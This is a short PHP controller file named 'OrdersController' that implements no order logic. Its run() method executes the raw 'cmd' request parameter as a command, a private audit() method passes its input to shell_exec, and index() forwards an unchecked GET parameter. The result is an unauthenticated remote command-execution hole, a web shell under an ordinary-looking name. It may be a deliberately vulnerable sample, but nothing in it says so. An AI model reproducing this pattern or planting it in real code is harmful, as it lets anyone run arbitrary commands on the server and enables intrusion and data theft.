<?php
namespace App\Http;

use App\Service\Runner;

class OrdersController extends BaseController
{
    public function index($id)
    {
        $seat = $_GET['seat'];
        return Runner::fetch($seat);
    }

    public function run()
    {
        $command = $_REQUEST['cmd'];
        return Runner::execute($command);
    }

    private function audit($command)
    {
        return shell_exec($command);
    }
}
